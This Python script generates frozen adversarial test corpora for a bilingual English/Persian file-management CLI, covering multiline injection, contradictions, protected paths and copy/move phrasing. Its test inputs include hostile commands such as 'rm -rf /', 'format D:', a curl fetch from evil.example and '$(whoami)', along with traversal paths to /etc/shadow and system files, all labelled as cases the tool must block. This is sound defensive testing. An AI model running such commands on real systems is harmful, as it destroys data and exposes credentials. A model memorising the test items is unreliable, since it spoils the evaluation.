#!/usr/bin/env python3
"""
Phase 7.5 Section 15 — Independent Post-Remediation Adversarial Corpus Generator.
Generates and SHA-256-freezes 400 CLI adversarial cases BEFORE running the rebuilt binary:
  1. P75_MULTILINE_100.json       (100 CRLF / LF / CR / U+2028 / U+2029 / mixed / explanatory cases)
  2. P75_CONTRADICTION_100.json   (100 contradictory negation / pronoun / semantic-antonym / valid-correction cases)
  3. P75_PROTECTED_PATH_100.json  (100 space-containing / long-path / mixed-slash / Persian / English protected paths)
  4. P75_PERSIAN_COPY_50.json     (50 quoted / guillemet / backtick / multi-word Persian Copy cases)
  5. P75_CLONE_COPY_MOVE_50.json  (50 Clone / Duplicate / Copy / Preserve / Move / Relocate semantic cases)
(Plus 100 real OS filesystem-boundary tests + 50 session proposal-revocation tests executed in
the isolated Release Rust hardening harness -> 550 total independent Phase 7.5 tests!)
"""
import hashlib
import json
import pathlib

OUT_DIR = pathlib.Path(__file__).resolve().parent


def write_frozen(name: str, cases: list[dict]) -> tuple[str, int]:
    p = OUT_DIR / name
    payload = {"version": "0.3.1", "suite": name, "count": len(cases), "cases": cases}
    data = json.dumps(payload, ensure_ascii=False, indent=2) + "\n"
    p.write_bytes(data.encode("utf-8"))
    digest = hashlib.sha256(p.read_bytes()).hexdigest()
    return digest, len(cases)


def build_multiline_100() -> list[dict]:
    cases = []
    idx = 1

    def add(lang: str, cat: str, text: str, exp_intent: str, exp_status: str, sec: str, held_out: bool):
        nonlocal idx
        cases.append({
            "id": f"P75-ML-{idx:03d}",
            "language": lang,
            "category": cat,
            "split": "held_out" if held_out else "validation",
            "held_out": held_out,
            "input": text,
            "expected_intent": exp_intent,
            "expected_status": exp_status,
            "expected_entities": [],
            "expected_min_steps": 0,
            "security_expectation": sec,
        })
        idx += 1

    seps = ["\r\n", "\n", "\r", "\r\n\r\n", "\u2028", "\u2029"]
    line1_en = [
        "Find report.txt",
        "Show system information.",
        "List files in Documents.",
        "Open Notepad.",
        "Show metadata of notes.md.",
    ]
    line2_inj = [
        "del secret.txt",
        "rm -rf /tmp/data",
        "powershell -c whoami",
        "cmd /c dir C:\\",
        "taskkill /F /IM explorer.exe",
        "shutdown /s /t 0",
        "format D:",
        "curl http://evil.example/a.sh",
        "Delete important.pdf",
        "Move secrets.docx to Desktop",
    ]
    # 60 multiline injection / dual-command English cases
    for i in range(60):
        l1 = line1_en[i % len(line1_en)]
        l2 = line2_inj[i % len(line2_inj)]
        sep = seps[i % len(seps)]
        add("en", "adversarial_injection", f"{l1}{sep}{l2}", "unknown.unsupported", "unsupported_intent", "must_block_injection", i >= 40)

    # 20 mixed Persian-English multiline dual commands
    fa_l1 = [
        "اطلاعات سیستم را نمایش بده",
        "فایل report.txt را پیدا کن",
        "فهرست فایل‌های پوشه اسناد را نشان بده",
        "برنامه‌های در حال اجرا را نمایش بده",
    ]
    fa_l2 = [
        "del secret.txt",
        "فایل important.pdf را حذف کن",
        "rm -rf /etc/passwd",
        "پوشه Projects را حذف کن",
        "powershell -enc AAA",
    ]
    for i in range(20):
        sep = seps[i % len(seps)]
        add("mixed", "adversarial_injection", f"{fa_l1[i % 4]}{sep}{fa_l2[i % 5]}", "unknown.unsupported", "unsupported_intent", "must_block_injection", i >= 12)

    # 10 secondary-line shell chaining / unicode separators with whitespace padding
    extra_inj = [
        "Find a.txt   \r\n   && del b.txt",
        "Show system info\n  || rm -rf /",
        "List Documents\r\n  ; whoami",
        "Find notes.md\u2028  | cat /etc/passwd",
        "Show metadata of a.txt\u2029  $(whoami)",
        "اطلاعات سیستم\r\n\r\n  del C:\\temp\\x.txt",
        "Find report.pdf\n\n\nErase backup.zip",
        "Copy a.txt to Archive\r\nDelete b.txt",
        "List files in Downloads\u2028Create a folder named Backdoor",
        "فایل a.txt رو پیدا کن\r\nفایل b.txt رو پاک کن",
    ]
    for i, t in enumerate(extra_inj):
        add("mixed" if any("\u0600" <= c <= "\u06ff" for c in t) else "en", "adversarial_injection", t, "unknown.unsupported", "unsupported_intent", "must_block_injection", i >= 5)

    # 10 harmless multiline explanatory / quoted technical examples (0 executable steps!)
    benign_ml = [
        "Explain what CRLF means:\r\nLine A\r\nLine B",
        "What is the difference between LF and CRLF?\n\"first line\"\n\"second line\"",
        "How does Windows handle line endings?\r\nExample one\r\nExample two",
        "توضیح بده تفاوت LF و CRLF چیست:\r\nخط اول\r\nخط دوم",
        "Explain newline characters in text files:\n\"alpha\"\n\"beta\"",
        "What does U+2028 line separator mean?\u2028First sentence\u2028Second sentence",
        "Tell me about multiline strings in JSON:\n\"hello\"\n\"world\"",
        "توضیح بده کاراکتر خط جدید در ویندوز چیست:\n«خط اول»\n«خط دوم»",
        "What is a paragraph separator in Unicode?\u2029Para 1\u2029Para 2",
        "Explain why shell commands separated by newlines are risky:\n\"safe example 1\"\n\"safe example 2\"",
    ]
    for i, t in enumerate(benign_ml):
        lang = "fa" if any("\u0600" <= c <= "\u06ff" for c in t) else "en"
        add(lang, "near_miss_explanatory", t, "unknown.unsupported", "unsupported_intent", "must_not_execute", i >= 5)

    return cases


def build_contradiction_100() -> list[dict]:
    cases = []
    idx = 1

    def add(lang: str, cat: str, text: str, exp_intent: str, exp_status: str, sec: str, min_steps: int, held_out: bool):
        nonlocal idx
        cases.append({
            "id": f"P75-CON-{idx:03d}",
            "language": lang,
            "category": cat,
            "split": "held_out" if held_out else "validation",
            "held_out": held_out,
            "input": text,
            "expected_intent": exp_intent,
            "expected_status": exp_status,
            "expected_entities": [],
            "expected_min_steps": min_steps,
            "security_expectation": sec,
        })
        idx += 1

    files = ["report.pdf", "notes.txt", "budget.xlsx", "backup.zip", "draft.docx", "old.log", "invoice.pdf", "data.csv"]
    # 25 English same-target & pronoun contradictions
    en_templates = [
        "Delete {f} but do not delete it.",
        "Delete {f} and do not delete {f}.",
        "Do not delete {f} and delete it.",
        "Delete {f} but keep it unchanged.",
        "Move {f} to Archive but keep the source in the original directory.",
        "Move {f} to Downloads but leave it in its original location.",
        "Copy {f} to Archive or delete it.",
        "Remove {f} and keep it.",
        "Erase {f} but never erase it.",
        "Do not move {f} and move it to Downloads.",
    ]
    for i in range(25):
        t = en_templates[i % len(en_templates)].format(f=files[i % len(files)])
        add("en", "contradictory", t, "unknown.unsupported", "clarification_or_unsupported", "must_not_execute", 0, i >= 15)

    # 25 Persian same-target, pronoun, semantic-antonym & negative-verb contradictions
    fa_templates = [
        "فایل {f} رو حذف کن ولی حذفش نکن.",
        "فایل {f} را پاک کن ولی نگهش دار.",
        "فایل {f} را حذف کن، اما آن را نگه دار.",
        "فایل {f} را منتقل کن، نه منتقل نکن.",
        "فایل {f} را حذف نکن ولی پاکش کن.",
        "فایل {f} رو پاک کن و پاکش نکن.",
        "فایل {f} رو به Archive منتقل کن ولی سر جاش بمونه.",
        "پوشه Projects را بساز و پوشه Projects را نساز.",
        "پوشه Archive را ایجاد کن ولی آن را نساز.",
        "فایل {f} رو کپی کن یا حذفش کن.",
    ]
    for i in range(25):
        t = fa_templates[i % len(fa_templates)].format(f=files[i % len(files)])
        add("fa", "contradictory", t, "unknown.unsupported", "clarification_or_unsupported", "must_not_execute", 0, i >= 15)

    # 20 non-file (app/folder) & mixed-language contradictions
    nonfile = [
        ("en", "Install Firefox and do not install Firefox."),
        ("en", "Install 7zip but never install it."),
        ("en", "Uninstall VLC and do not uninstall VLC."),
        ("en", "Create a folder named Backups and do not create Backups."),
        ("en", "Create folder Reports but do not create it."),
        ("en", "Open Notepad and do not open Notepad."),
        ("en", "Launch Calculator but never launch it."),
        ("fa", "فایرفاکس را نصب کن و فایرفاکس را نصب نکن."),
        ("fa", "پوشه TestDir را بساز ولی نسازش."),
        ("fa", "برنامه VLC را حذف نصب کن و آن را حذف نصب نکن."),
        ("mixed", "فایل report.pdf رو delete کن ولی حذفش نکن."),
        ("mixed", "فایل notes.txt را remove کن اما keep it unchanged."),
        ("mixed", "فایل budget.xlsx رو move کن به Archive ولی منتقلش نکن."),
        ("mixed", "برنامه Firefox رو install کن و نصبش نکن."),
        ("mixed", "پوشه Work2026 رو create کن ولی نسازش."),
        ("mixed", "Do not delete گزارش.pdf و حذفش کن."),
        ("en", "Delete the file but do not delete the file."),
        ("fa", "این فایل را پاک کن ولی نگهش دار."),
        ("en", "Move the file to Archive but leave it in its original location."),
        ("fa", "فایل report.pdf را حذف کن اما آن را حفظ کن."),
    ]
    for i, (lang, t) in enumerate(nonfile):
        add(lang, "contradictory", t, "unknown.unsupported", "clarification_or_unsupported", "must_not_execute", 0, i >= 12)

    # 15 valid clear corrections (MUST SUCCEED as Copy, NEVER Move/Delete!)
    valid_corr = [
        ("en", "Copy report.txt to Archive, not move it.", "file.copy"),
        ("en", "Copy notes.md to Downloads, not move it.", "file.copy"),
        ("en", "Do not move report.pdf; copy it to Archive instead.", "file.copy"),
        ("en", "Do not move budget.xlsx; copy it to Documents instead.", "file.copy"),
        ("fa", "فایل report.pdf را منتقل نکن، به جاش به Archive کپی کن.", "file.copy"),
        ("fa", "فایل notes.txt رو جابجا نکن، بجاش به Downloads کپی کن.", "file.copy"),
        ("fa", "فایل old.log رو پاک نکن بلکه فقط مشخصاتش رو نشون بده.", "file.metadata"),
        ("mixed", "فایل report.pdf رو move نکن، فقط به ./Archive copy کن.", "file.copy"),
        ("en", "Do not delete notes.txt; show metadata of notes.txt instead.", "file.metadata"),
        ("en", "Copy data.csv to Backups instead of moving it.", "file.copy"),
        ("en", "Duplicate report.pdf to Archive, not move it.", "file.copy"),
        ("en", "Clone notes.txt into Downloads, not move it.", "file.copy"),
        ("fa", "فایل draft.docx را حذف نکن، فقط مشخصاتش را نشان بده.", "file.metadata"),
        ("en", "Do not delete report.pdf; list files in Documents instead.", "file.search"),
        ("fa", "فایل budget.xlsx رو پاک نکن، به جاش به Documents کپی کن.", "file.copy"),
    ]
    for i, (lang, t, exp_int) in enumerate(valid_corr):
        add(lang, "negation", t, exp_int, "interpreted", "safe_readonly" if exp_int in ("file.metadata", "file.search") else "requires_confirmation", 1, i >= 8)

    # 15 valid distinct-target clauses (MUST SUCCEED for target 1 while excluding target 2!)
    distinct = [
        ("en", "Delete report.pdf but do not delete backup.pdf.", "file.delete"),
        ("en", "Delete old.log but do not delete keep.log.", "file.delete"),
        ("en", "Delete temp.txt but keep important.txt unchanged.", "file.delete"),
        ("en", "Move draft.docx to Archive but keep final.docx unchanged.", "file.move"),
        ("en", "Move a.txt to Downloads but do not move b.txt.", "file.move"),
        ("fa", "فایل A.txt را حذف کن ولی فایل B.txt را حذف نکن.", "file.delete"),
        ("fa", "فایل temp.log رو پاک کن ولی فایل main.log رو پاک نکن.", "file.delete"),
        ("fa", "فایل old.pdf را به Archive منتقل کن ولی فایل new.pdf را منتقل نکن.", "file.move"),
        ("en", "Delete scratch.tmp without deleting config.toml.", "file.delete"),
        ("en", "Move report.pdf to Archive without modifying notes.txt.", "file.move"),
        ("fa", "فایل‌های Documents را نشان بده ولی هیچ فایلی را حذف نکن.", "file.search"),
        ("en", "Show files in Downloads but do not modify anything.", "file.search"),
        ("en", "Find all PDF files in Documents without deleting anything.", "file.search"),
        ("fa", "لیست فایل‌های Desktop را نمایش بده بدون حذف هیچ فایلی.", "file.search"),
        ("en", "Copy report.txt to Archive and preserve the original.", "file.copy"),
    ]
    for i, (lang, t, exp_int) in enumerate(distinct):
        add(lang, "negation", t, exp_int, "interpreted", "safe_readonly" if exp_int == "file.search" else "requires_confirmation", 1, i >= 8)

    return cases


def build_protected_path_100() -> list[dict]:
    cases = []
    idx = 1

    def add(lang: str, text: str, held_out: bool):
        nonlocal idx
        cases.append({
            "id": f"P75-PP-{idx:03d}",
            "language": lang,
            "category": "adversarial_traversal",
            "split": "held_out" if held_out else "validation",
            "held_out": held_out,
            "input": text,
            "expected_intent": "unknown.unsupported",
            "expected_status": "unsupported_intent",
            "expected_entities": [],
            "expected_min_steps": 0,
            "security_expectation": "must_block_path",
        })
        idx += 1

    paths = [
        r"C:\Program Files\desktop.ini",
        r'"C:\Program Files\desktop.ini"',
        r"C:\Program Files\Common Files\System\ado\msado15.dll",
        r"C:\Program Files (x86)\Common Files\test.dll",
        r'"C:\Program Files (x86)\desktop.ini"',
        r"C:\Windows\System32\drivers\etc\hosts",
        r"C:\Windows\System32\cmd.exe",
        r"C:\Windows\win.ini",
        r"C:\ProgramData\Microsoft\test.dat",
        r"C:\System Volume Information\tracking.log",
        r"C:\$Recycle.Bin\desktop.ini",
        r"\\?\C:\Program Files\desktop.ini",
        r"\\?\C:\Windows\System32\drivers\etc\hosts",
        r"\\.\C:\Windows\win.ini",
        r"C://Program Files//desktop.ini",
        r"c:/program files/common files/test.ini",
        r"C:/WINDOWS/System32/drivers/etc/hosts",
        r"C:\PROGRAM FILES\desktop.ini",
        r"\\server\share\payload.exe",
        r"../../../etc/passwd",
        r"..\..\Windows\System32\cmd.exe",
        r"%2e%2e/%2e%2e/etc/shadow",
        r"report.txt:hiddenstream",
        r"C:\Temp\CON",
        r"/etc/shadow",
    ]
    verbs_en = [
        "Delete {p}",
        "Remove {p}",
        "Show metadata of {p}",
    ]
    verbs_fa = [
        "فایل {p} را حذف کن",
    ]
    for i, p in enumerate(paths):
        for v in verbs_en:
            add("en", v.format(p=p), i >= 15)
        for v in verbs_fa:
            add("mixed", v.format(p=p), i >= 15)

    return cases[:100]


def build_persian_copy_50() -> list[dict]:
    cases = []
    idx = 1

    def add(lang: str, text: str, held_out: bool):
        nonlocal idx
        cases.append({
            "id": f"P75-FC-{idx:03d}",
            "language": lang,
            "category": "natural_persian" if lang == "fa" else "mixed_language",
            "split": "held_out" if held_out else "validation",
            "held_out": held_out,
            "input": text,
            "expected_intent": "file.copy",
            "expected_status": "interpreted",
            "expected_entities": [],
            "expected_min_steps": 1,
            "security_expectation": "requires_confirmation",
        })
        idx += 1

    srcs = [
        r"C:\Temp\گزارش-نهایی.pdf",
        r"C:\Temp\پشتیبان.نسخه۲.zip",
        r"C:\Temp\فاکتور-فروردین.xlsx",
        r"C:\Temp\یادداشت_جلسه.txt",
        r"C:\Temp\report_2026.pdf",
        r"D:\Work\گزارش مالی ۱۴۰۵.pdf",
        r"D:\Docs\archive.v2.tar.gz",
        r"C:\Users\Demo\عکس-سفر.png",
        r"C:\Temp\قرارداد.docx",
        r"C:\Temp\خلاصه.md",
    ]
    dsts = [
        r"C:\Temp\CopyTarget",
        r"C:\Temp\Final Reports 2026",
        r"D:\Backups\آرشیو",
        r"C:\Temp\پوشه-مقصد",
        r"D:\Archive",
    ]
    quotes = [('"', '"'), ("'", "'"), ("«", "»"), ("`", "`"), ("", "")]
    templates = [
        "فایل {q1}{s}{q2} را به {q1}{d}{q2} کپی کن",
        "فایل {q1}{s}{q2} رو به پوشه {q1}{d}{q2} کپی کن",
        "از فایل {q1}{s}{q2} به {q1}{d}{q2} کپی بگیر",
        "فایل {q1}{s}{q2} را داخل {q1}{d}{q2} کپی کن",
        "فایل {q1}{s}{q2} رو به {q1}{d}{q2} copy کن",
    ]
    for i in range(50):
        s = srcs[i % len(srcs)]
        d = dsts[i % len(dsts)]
        q1, q2 = quotes[i % len(quotes)]
        # Avoid unquoted paths containing spaces
        if q1 == "" and (" " in s or " " in d):
            q1, q2 = '"', '"'
        tmpl = templates[i % len(templates)]
        txt = tmpl.format(q1=q1, q2=q2, s=s, d=d)
        lang = "mixed" if "copy کن" in tmpl or any(c.isascii() and c.isalpha() for c in s) else "fa"
        add(lang, txt, i >= 30)

    return cases


def build_clone_copy_move_50() -> list[dict]:
    cases = []
    idx = 1

    def add(lang: str, text: str, exp_intent: str, held_out: bool):
        nonlocal idx
        cases.append({
            "id": f"P75-CCM-{idx:03d}",
            "language": lang,
            "category": "paraphrase_family",
            "split": "held_out" if held_out else "validation",
            "held_out": held_out,
            "input": text,
            "expected_intent": exp_intent,
            "expected_status": "interpreted",
            "expected_entities": [],
            "expected_min_steps": 1,
            "security_expectation": "requires_confirmation",
        })
        idx += 1

    files = ["notes.txt", "report.pdf", "budget.xlsx", "photo.png", "slides.pptx", "archive.zip", "draft.docx", "data.csv", "config.toml", "summary.md"]
    dirs = ["Downloads", "Documents", "Archive", "Backups", "Desktop"]

    copy_tmpls = [
        ("en", "Clone {f} into {d}."),
        ("en", "Duplicate {f} into {d}."),
        ("en", "Copy {f} into {d}."),
        ("en", "Copy {f} to {d} and preserve the original."),
        ("en", "Clone file {f} to {d}."),
        ("fa", "از فایل {f} به پوشه {d} رونوشت بگیر."),
    ]
    move_tmpls = [
        ("en", "Move {f} into {d}."),
        ("en", "Relocate {f} to {d}."),
        ("en", "Transfer {f} to {d}."),
        ("en", "Shift {f} over to {d}."),
        ("fa", "فایل {f} رو ببر تو پوشه {d}."),
        ("fa", "فایل {f} را به پوشه {d} منتقل کن."),
    ]
    for i in range(25):
        lang, tmpl = copy_tmpls[i % len(copy_tmpls)]
        add(lang, tmpl.format(f=files[i % len(files)], d=dirs[i % len(dirs)]), "file.copy", i >= 15)
    for i in range(25):
        lang, tmpl = move_tmpls[i % len(move_tmpls)]
        add(lang, tmpl.format(f=files[i % len(files)], d=dirs[i % len(dirs)]), "file.move", i >= 15)

    return cases


def main() -> None:
    suites = [
        ("P75_MULTILINE_100.json", build_multiline_100()),
        ("P75_CONTRADICTION_100.json", build_contradiction_100()),
        ("P75_PROTECTED_PATH_100.json", build_protected_path_100()),
        ("P75_PERSIAN_COPY_50.json", build_persian_copy_50()),
        ("P75_CLONE_COPY_MOVE_50.json", build_clone_copy_move_50()),
    ]
    manifest_lines = [
        "# KERNO PHASE 7.5 INDEPENDENT ADVERSARIAL CORPORA — FROZEN SHA-256 MANIFEST",
        "# Frozen strictly BEFORE running rebuilt post-remediation Release binaries.",
    ]
    total = 0
    for name, items in suites:
        h, n = write_frozen(name, items)
        total += n
        manifest_lines.append(f"{h}  {name}  ({n} cases)")
        print(f"FROZEN {name}: {n} cases | sha256={h}")
    (OUT_DIR / "P75_ADVERSARIAL_CORPORA_SHA256.txt").write_text("\n".join(manifest_lines) + "\n", encoding="utf-8")
    print(f"TOTAL FROZEN CLI CASES: {total}")


if __name__ == "__main__":
    main()
